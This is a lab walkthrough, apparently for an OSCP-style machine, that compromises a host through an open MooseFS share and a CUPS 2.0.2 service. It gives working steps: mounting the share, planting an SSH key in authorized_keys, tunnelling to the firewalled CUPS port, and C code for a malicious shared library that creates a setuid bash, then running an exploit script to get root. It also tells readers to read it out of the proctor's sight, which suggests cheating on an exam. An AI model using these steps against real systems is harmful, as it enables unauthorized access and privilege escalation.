# MFS .107 WalkThrough

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/Archive/Moosef_107/MFS .107 WalkThrough.pdf`
> Category: `misc`

## Page 1

MFS .107 WalkThrough
      MFS 80 Web App




MFS .107 WalkThrough
!!! Make sure You are reading beyound proctor's sight !!!


MFS 80 Web App
install relative tools


  1    sudo apt install moosefs-client moosefs-cli moosefs-common


We can see in web page , there is no limit to mount files

so, mount them


  1    sudo mkdir /mnt/MFS_meta/
  2    sudo mfsmount /mnt/MFS_meta/ -H 192.168.**.107


We can see it is home if Synced brian , add public key to it


  1    ssh-keygen
  2    cd .ssh/
  3    cat id_rsa.pub >> /mnt/MFS_meta/.ssh/authorized_keys
  4    ssh -i id_rsa brain@192.168.**.107


now, you can get local.txt



by lines.sh you can find that this machine have a service CUPS 2.0.2 and it is blocked by Firewall


  1    ssh -N -L 1234:127.0.0.1:631 brian@192.168.**.107 -i ~/.ssh/id_rsa


generate a payload

source code(exp.c):

## Page 2

1   #include <stdio.h>
  2   #include <stdlib.h>
  3
  4   static void inject() __attribute__((constructor));
  5
  6   void inject(){
  7          system("cp /bin/bash /tmp/bash && chmod 7777 /tmp/bash && /tmp/bash -
      p");
  8   }


compile


  1   gcc -shared -o ./exp.so -fPIC exp.c


Now, exploit by below command


  1   python exp.py -a 127.0.0.1 -b 1234 -c exp.so
  2   python exp.py -a 127.0.0.1 -b 1234 -f


On victim


  1   ./bash -p


You're root now!
